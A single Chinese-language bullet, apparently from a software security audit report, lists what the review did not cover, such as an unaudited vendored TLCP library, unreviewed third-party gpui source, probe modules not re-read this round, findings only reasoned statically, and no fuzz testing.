- **未覆盖 / 限制**：`vendor/gm-tlcp-0.8.1` 未逐行审计（仅经依赖关系与 e2e）；`gpui` 等第三方依赖源码未审；`page_kafka.rs` 订阅列表渲染与帧开销、`probe/tls.rs`/`probe/ssh.rs`/`probe/mod.rs` 主体实现未在本轮逐行复读（L-6 修复由 12-21 主审复现与 R3 抽检覆盖）；N-6、N-8、N-11 等为静态推演未实机复现；动态 fuzz 未做。
